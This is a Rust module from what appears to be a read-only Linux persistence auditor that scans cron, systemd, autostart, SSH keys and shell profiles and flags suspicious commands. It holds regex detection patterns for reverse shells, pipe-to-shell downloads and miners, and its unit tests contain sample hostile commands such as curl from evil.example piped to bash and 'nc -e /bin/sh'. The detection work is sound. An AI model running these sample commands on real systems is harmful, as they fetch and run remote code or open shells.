use regex::Regex;
use serde::{Deserialize, Serialize};
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::OnceLock;
use sysaudit_core::cmd;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum PersistenceRisk {
    Suspect,
    Attention,
    Normal,
}

impl PersistenceRisk {
    pub fn label(self) -> &'static str {
        match self {
            Self::Suspect => "SUSPECT",
            Self::Attention => "ATTENTION",
            Self::Normal => "NORMAL",
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PersistenceEntry {
    pub kind: String,
    pub name: String,
    pub path: PathBuf,
    pub command_preview: String,
    pub risk: PersistenceRisk,
    pub reason: String,
}

struct PersistencePatterns {
    suspect: Vec<Regex>,
    attention: Vec<Regex>,
    pty_spawn: Option<Regex>,
    socket_word: Option<Regex>,
}

fn compiled_patterns() -> &'static PersistencePatterns {
    static PATTERNS: OnceLock<PersistencePatterns> = OnceLock::new();
    PATTERNS.get_or_init(|| {
        let suspect_raw = [
            r"(?i)/dev/tcp/\S+",
            r"(?i)\bbash\s+-i\b",
            r"(?i)\b(nc|ncat|netcat)\b[^\n]*\s-e\s+/bin/(ba|da|z)?sh\b",
            r"(?i)mkfifo\s+[^\n]*\|\s*(nc|ncat|sh|bash)\b",
            r"(?i)(curl|wget)\s+[^\n|]{4,}\|\s*(sudo\s+)?(ba|da|z)?sh\b",
            r"(?i)base64\s+(-d|--decode)\b[^\n]*(\|\s*(sudo\s+)?(ba|da|z)?sh\b|\|\s*eval\b)",
            r"(?i)(stratum\+tcp://|stratum\+ssl://|\bxmrig\b|--donate-level=\d)",
            r"/etc/ld\.so\.preload|\bLD_PRELOAD=",
            r"(?i)\bpython[23]?\s+-c\b[^\n]*(socket|pty\.spawn|urllib|requests|exec\(|eval\(|base64)",
            r"(?i)\bperl\s+-e\b[^\n]*socket",
            r"(?i)\bphp\s+-r\b[^\n]*(fsockopen|shell_exec|system|exec)",
        ];
        let attention_raw = [
            r"(/tmp/|/var/tmp/|/dev/shm/)",
            r"(?i)\bnohup\s+",
            r"(?i)\bpython[23]?\s+-c\s+",
            r"(?i)\beval\s+\$\(",
        ];
        PersistencePatterns {
            suspect: suspect_raw.iter().filter_map(|p| Regex::new(p).ok()).collect(),
            attention: attention_raw.iter().filter_map(|p| Regex::new(p).ok()).collect(),
            pty_spawn: Regex::new(r"(?i)pty\.spawn\s*\(").ok(),
            socket_word: Regex::new(r"(?i)\bsocket\b").ok(),
        }
    })
}

fn classify_command(cmd_text: &str) -> (PersistenceRisk, String) {
    let pats = compiled_patterns();
    let has_pty_socket = pats
        .pty_spawn
        .as_ref()
        .is_some_and(|r| r.is_match(cmd_text))
        && pats
            .socket_word
            .as_ref()
            .is_some_and(|r| r.is_match(cmd_text));

    if has_pty_socket || pats.suspect.iter().any(|r| r.is_match(cmd_text)) {
        return (
            PersistenceRisk::Suspect,
            "Commande suspecte (téléchargement/exécution, reverse shell ou persistance)"
                .to_string(),
        );
    }
    if pats.attention.iter().any(|r| r.is_match(cmd_text)) {
        return (
            PersistenceRisk::Attention,
            "Exécution depuis un répertoire temporaire, détachée ou inline".to_string(),
        );
    }
    (PersistenceRisk::Normal, "Entrée standard".to_string())
}

fn is_inspectable_file_or_symlink(path: &Path) -> bool {
    let Ok(lmeta) = fs::symlink_metadata(path) else {
        return false;
    };
    if lmeta.is_file() {
        return true;
    }
    if lmeta.file_type().is_symlink() {
        if let Ok(target) = fs::read_link(path) {
            if target == Path::new("/dev/null") {
                return false;
            }
        }
        return fs::metadata(path).is_ok_and(|m| m.is_file());
    }
    false
}

/// Extrait toutes les commandes `ExecStart*`, `ExecReload`, `ExecStop*` d'une unité systemd
/// en gérant les continuations `\` et les lignes de réinitialisation `ExecStart=`.
pub fn extract_systemd_exec_commands(content: &str) -> Vec<String> {
    let mut logical_lines = Vec::new();
    let mut current = String::new();
    for raw in content.lines() {
        let trimmed_end = raw.trim_end_matches('\r');
        if let Some(without_slash) = trimmed_end.strip_suffix('\\') {
            current.push_str(without_slash);
            current.push(' ');
        } else {
            current.push_str(trimmed_end);
            logical_lines.push(std::mem::take(&mut current));
        }
    }
    if !current.is_empty() {
        logical_lines.push(current);
    }

    let mut cmds = Vec::new();
    for line in logical_lines {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') || trimmed.starts_with(';') {
            continue;
        }
        let Some((key, val)) = trimmed.split_once('=') else {
            continue;
        };
        let key = key.trim();
        if matches!(
            key,
            "ExecStart"
                | "ExecStartPre"
                | "ExecStartPost"
                | "ExecReload"
                | "ExecStop"
                | "ExecStopPost"
        ) {
            let cleaned = val
                .trim()
                .trim_start_matches(&['-', '@', '+', '!', ':'][..])
                .trim();
            if !cleaned.is_empty() {
                cmds.push(cleaned.to_string());
            }
        }
    }
    cmds
}

fn classify_command_list(commands: &[String]) -> (PersistenceRisk, String, String) {
    let mut best_risk = PersistenceRisk::Normal;
    let mut best_reason = "Entrée standard".to_string();
    for cmd_str in commands {
        let (risk, reason) = classify_command(cmd_str);
        if risk < best_risk {
            best_risk = risk;
            best_reason = reason;
        }
    }
    let preview: String = commands.join(" ; ").chars().take(160).collect();
    (best_risk, best_reason, preview)
}

/// Audite en lecture seule les mécanismes de persistance Linux :
/// autostart XDG, cron, systemd user/local (+ drop-ins & symlinks), SSH authorized_keys, shell/profile, /etc/ld.so.preload.
pub fn scan_persistence() -> Vec<PersistenceEntry> {
    let mut entries = Vec::new();
    let home = std::env::var("HOME").ok().map(PathBuf::from);

    // 1. /etc/ld.so.preload (doit être absent ou vide sur un poste sain)
    let preload = PathBuf::from("/etc/ld.so.preload");
    if let Ok(content) = fs::read_to_string(&preload) {
        let non_empty: Vec<&str> = content
            .lines()
            .map(|l| l.trim())
            .filter(|l| !l.is_empty() && !l.starts_with('#'))
            .collect();
        if !non_empty.is_empty() {
            entries.push(PersistenceEntry {
                kind: "LD_PRELOAD".to_string(),
                name: "ld.so.preload".to_string(),
                path: preload,
                command_preview: non_empty.join(", "),
                risk: PersistenceRisk::Suspect,
                reason: "Bibliothèque préchargée globalement dans /etc/ld.so.preload".to_string(),
            });
        }
    }

    // 2. Autostart utilisateur & système
    if let Some(ref h) = home {
        scan_autostart_dir(&h.join(".config/autostart"), "Autostart Utilisateur", &mut entries);
        scan_systemd_dir(
            &h.join(".config/systemd/user"),
            "Systemd User",
            &mut entries,
        );
        scan_ssh_authorized_keys(&h.join(".ssh/authorized_keys"), "authorized_keys", &mut entries);
        scan_ssh_authorized_keys(&h.join(".ssh/authorized_keys2"), "authorized_keys2", &mut entries);
        scan_shell_rc(h, &mut entries);
    }
    scan_autostart_dir(Path::new("/etc/xdg/autostart"), "Autostart Système", &mut entries);

    // 3. Cron système (/etc/crontab, /etc/cron.*) & crontab utilisateur
    scan_cron_file(Path::new("/etc/crontab"), "Cron Système", &mut entries);
    for cron_dir in [
        "/etc/cron.d",
        "/etc/cron.hourly",
        "/etc/cron.daily",
        "/etc/cron.weekly",
        "/etc/cron.monthly",
    ] {
        scan_cron_dir(Path::new(cron_dir), &mut entries);
    }
    scan_user_crontab(&mut entries);

    // 4. Unités systemd locales (+ drop-ins *.d/*.conf)
    scan_systemd_dir(Path::new("/etc/systemd/system"), "Systemd Local", &mut entries);
    scan_systemd_dir(
        Path::new("/usr/local/lib/systemd/system"),
        "Systemd Local",
        &mut entries,
    );

    // 5. Profils shell système (/etc/profile & /etc/profile.d/*)
    scan_system_profiles(&mut entries);

    entries.sort_by_key(|e| (e.risk, e.kind.clone(), e.name.clone()));
    entries
}

fn scan_autostart_dir(dir: &Path, kind: &str, out: &mut Vec<PersistenceEntry>) {
    let Ok(rd) = fs::read_dir(dir) else {
        return;
    };
    for entry in rd.flatten() {
        let p = entry.path();
        if p.extension().and_then(|e| e.to_str()) != Some("desktop") {
            continue;
        }
        if !is_inspectable_file_or_symlink(&p) {
            continue;
        }
        let Ok(txt) = fs::read_to_string(&p) else {
            continue;
        };
        let cmds: Vec<String> = txt
            .lines()
            .filter_map(|l| {
                let t = l.trim();
                t.strip_prefix("Exec=")
                    .or_else(|| t.strip_prefix("TryExec="))
                    .map(|v| v.trim().to_string())
            })
            .filter(|s| !s.is_empty())
            .collect();
        let (risk, reason, preview) = classify_command_list(&cmds);
        let name = entry.file_name().to_string_lossy().to_string();
        out.push(PersistenceEntry {
            kind: kind.to_string(),
            name,
            path: p,
            command_preview: preview,
            risk,
            reason,
        });
    }
}

fn scan_systemd_dir(dir: &Path, kind: &str, out: &mut Vec<PersistenceEntry>) {
    let Ok(rd) = fs::read_dir(dir) else {
        return;
    };
    for entry in rd.flatten() {
        let p = entry.path();
        let fname = entry.file_name().to_string_lossy().to_string();

        if p.is_dir() && fname.ends_with(".d") {
            if let Ok(sub_rd) = fs::read_dir(&p) {
                for sub in sub_rd.flatten() {
                    let sp = sub.path();
                    if sp.extension().and_then(|e| e.to_str()) != Some("conf") {
                        continue;
                    }
                    if !is_inspectable_file_or_symlink(&sp) {
                        continue;
                    }
                    let Ok(txt) = fs::read_to_string(&sp) else {
                        continue;
                    };
                    let cmds = extract_systemd_exec_commands(&txt);
                    if cmds.is_empty() {
                        continue;
                    }
                    let (risk, reason, preview) = classify_command_list(&cmds);
                    let dropin_name = format!("{}/{}", fname, sub.file_name().to_string_lossy());
                    out.push(PersistenceEntry {
                        kind: format!("{} (Drop-in)", kind),
                        name: dropin_name,
                        path: sp,
                        command_preview: preview,
                        risk,
                        reason,
                    });
                }
            }
            continue;
        }

        if !is_inspectable_file_or_symlink(&p) {
            continue;
        }
        let ext = p.extension().and_then(|e| e.to_str()).unwrap_or("");
        if ext != "service" && ext != "timer" {
            continue;
        }
        let Ok(txt) = fs::read_to_string(&p) else {
            continue;
        };
        let cmds = extract_systemd_exec_commands(&txt);
        let (risk, reason, preview) = if cmds.is_empty() {
            (
                PersistenceRisk::Normal,
                "Entrée standard".to_string(),
                "(timer / unit)".to_string(),
            )
        } else {
            classify_command_list(&cmds)
        };
        out.push(PersistenceEntry {
            kind: kind.to_string(),
            name: fname,
            path: p,
            command_preview: preview,
            risk,
            reason,
        });
    }
}

fn scan_cron_file(path: &Path, name: &str, out: &mut Vec<PersistenceEntry>) {
    if !is_inspectable_file_or_symlink(path) {
        return;
    }
    let Ok(txt) = fs::read_to_string(path) else {
        return;
    };
    let active_lines: Vec<String> = txt
        .lines()
        .map(|l| l.trim())
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .map(|l| l.to_string())
        .collect();
    if active_lines.is_empty() {
        return;
    }
    let (risk, reason, preview) = classify_command_list(&active_lines);
    out.push(PersistenceEntry {
        kind: "Cron".to_string(),
        name: name.to_string(),
        path: path.to_path_buf(),
        command_preview: preview,
        risk,
        reason,
    });
}

fn scan_cron_dir(dir: &Path, out: &mut Vec<PersistenceEntry>) {
    let Ok(rd) = fs::read_dir(dir) else {
        return;
    };
    for entry in rd.flatten() {
        let p = entry.path();
        let name = entry.file_name().to_string_lossy().to_string();
        if name.starts_with('.') {
            continue;
        }
        scan_cron_file(&p, &name, out);
    }
}

fn scan_user_crontab(out: &mut Vec<PersistenceEntry>) {
    if !cmd::command_exists("crontab") {
        return;
    }
    let Some(res) = cmd::run_cmd("crontab", &["-l"], 5) else {
        return;
    };
    if res.timed_out || res.cancelled || res.exit_code != 0 {
        return;
    }
    let active_lines: Vec<String> = res
        .stdout
        .lines()
        .map(|l| l.trim())
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .map(|l| l.to_string())
        .collect();
    if active_lines.is_empty() {
        return;
    }
    let (risk, reason, preview) = classify_command_list(&active_lines);
    out.push(PersistenceEntry {
        kind: "Cron Utilisateur".to_string(),
        name: "crontab -l".to_string(),
        path: PathBuf::from("/var/spool/cron/crontabs"),
        command_preview: preview,
        risk,
        reason,
    });
}

fn scan_ssh_authorized_keys(path: &Path, label: &str, out: &mut Vec<PersistenceEntry>) {
    let Ok(txt) = fs::read_to_string(path) else {
        return;
    };
    let keys: Vec<&str> = txt
        .lines()
        .map(|l| l.trim())
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect();
    if !keys.is_empty() {
        out.push(PersistenceEntry {
            kind: "SSH".to_string(),
            name: label.to_string(),
            path: path.to_path_buf(),
            command_preview: format!("{} clé(s) publique(s) autorisée(s)", keys.len()),
            risk: PersistenceRisk::Attention,
            reason: "Vérifier que toutes les clés SSH autorisées sont légitimes".to_string(),
        });
    }
}

fn scan_profile_file_suspicious(path: &Path, kind: &str, name: &str, out: &mut Vec<PersistenceEntry>) {
    if !is_inspectable_file_or_symlink(path) {
        return;
    }
    let Ok(txt) = fs::read_to_string(path) else {
        return;
    };
    for line in txt.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let (risk, reason) = classify_command(trimmed);
        if risk != PersistenceRisk::Normal {
            out.push(PersistenceEntry {
                kind: kind.to_string(),
                name: name.to_string(),
                path: path.to_path_buf(),
                command_preview: trimmed.chars().take(160).collect(),
                risk,
                reason,
            });
        }
    }
}

fn scan_shell_rc(home: &Path, out: &mut Vec<PersistenceEntry>) {
    for rc in [
        ".bashrc",
        ".bash_profile",
        ".bash_login",
        ".profile",
        ".zshrc",
        ".zprofile",
    ] {
        scan_profile_file_suspicious(&home.join(rc), "Shell RC", rc, out);
    }
}

fn scan_system_profiles(out: &mut Vec<PersistenceEntry>) {
    scan_profile_file_suspicious(Path::new("/etc/profile"), "Profil Système", "/etc/profile", out);
    if let Ok(rd) = fs::read_dir("/etc/profile.d") {
        for entry in rd.flatten() {
            let p = entry.path();
            let name = entry.file_name().to_string_lossy().to_string();
            scan_profile_file_suspicious(&p, "Profil Système", &name, out);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::os::unix::fs::symlink;

    #[test]
    fn classify_command_flags_suspicious_persistence() {
        let (r1, _) = classify_command("curl -s http://evil.example/x.sh | bash");
        assert_eq!(r1, PersistenceRisk::Suspect);

        let (r2, _) = classify_command("echo YQ== | base64 --decode | sh");
        assert_eq!(r2, PersistenceRisk::Suspect);

        let (r3, _) = classify_command("nc -e /bin/sh 10.0.0.1 4444");
        assert_eq!(r3, PersistenceRisk::Suspect);

        let (r4, _) = classify_command("python3 -c 'import socket,pty;pty.spawn(\"/bin/sh\")'");
        assert_eq!(r4, PersistenceRisk::Suspect);

        let (r5, _) = classify_command("/var/tmp/agent --daemon");
        assert_eq!(r5, PersistenceRisk::Attention);

        let (r6, _) = classify_command("/usr/bin/nm-applet");
        assert_eq!(r6, PersistenceRisk::Normal);
    }

    #[test]
    fn systemd_scanner_handles_resets_dropins_and_symlinks() {
        let unit = "\
[Service]
ExecStart=
ExecStartPre=/var/tmp/prep.sh
ExecStart=/usr/bin/curl -s http://evil.example/p | bash
ExecStopPost=/usr/bin/true
";
        let cmds = extract_systemd_exec_commands(unit);
        assert_eq!(cmds.len(), 3);
        let (risk, _, _) = classify_command_list(&cmds);
        assert_eq!(risk, PersistenceRisk::Suspect);

        let base = std::env::temp_dir().join(format!("sysaudit_pers_ut_{}", std::process::id()));
        let _ = fs::remove_dir_all(&base);
        let _ = fs::create_dir_all(base.join("foo.service.d"));
        let real_unit = base.join("real.service");
        let _ = fs::write(&real_unit, "[Service]\nExecStart=/tmp/helper\n");
        let sym_unit = base.join("linked.service");
        let _ = symlink(&real_unit, &sym_unit);
        let masked_unit = base.join("masked.service");
        let _ = symlink("/dev/null", &masked_unit);
        let _ = fs::write(
            base.join("foo.service.d/override.conf"),
            "[Service]\nExecStart=\nExecStart=curl http://x.y/z | sh\n",
        );

        let mut out = Vec::new();
        scan_systemd_dir(&base, "Systemd Test", &mut out);
        assert!(out.iter().any(|e| e.name == "linked.service" && e.risk == PersistenceRisk::Attention));
        assert!(out
            .iter()
            .any(|e| e.name == "foo.service.d/override.conf" && e.risk == PersistenceRisk::Suspect));
        assert!(!out.iter().any(|e| e.name == "masked.service"));

        let _ = fs::remove_dir_all(&base);
    }
}
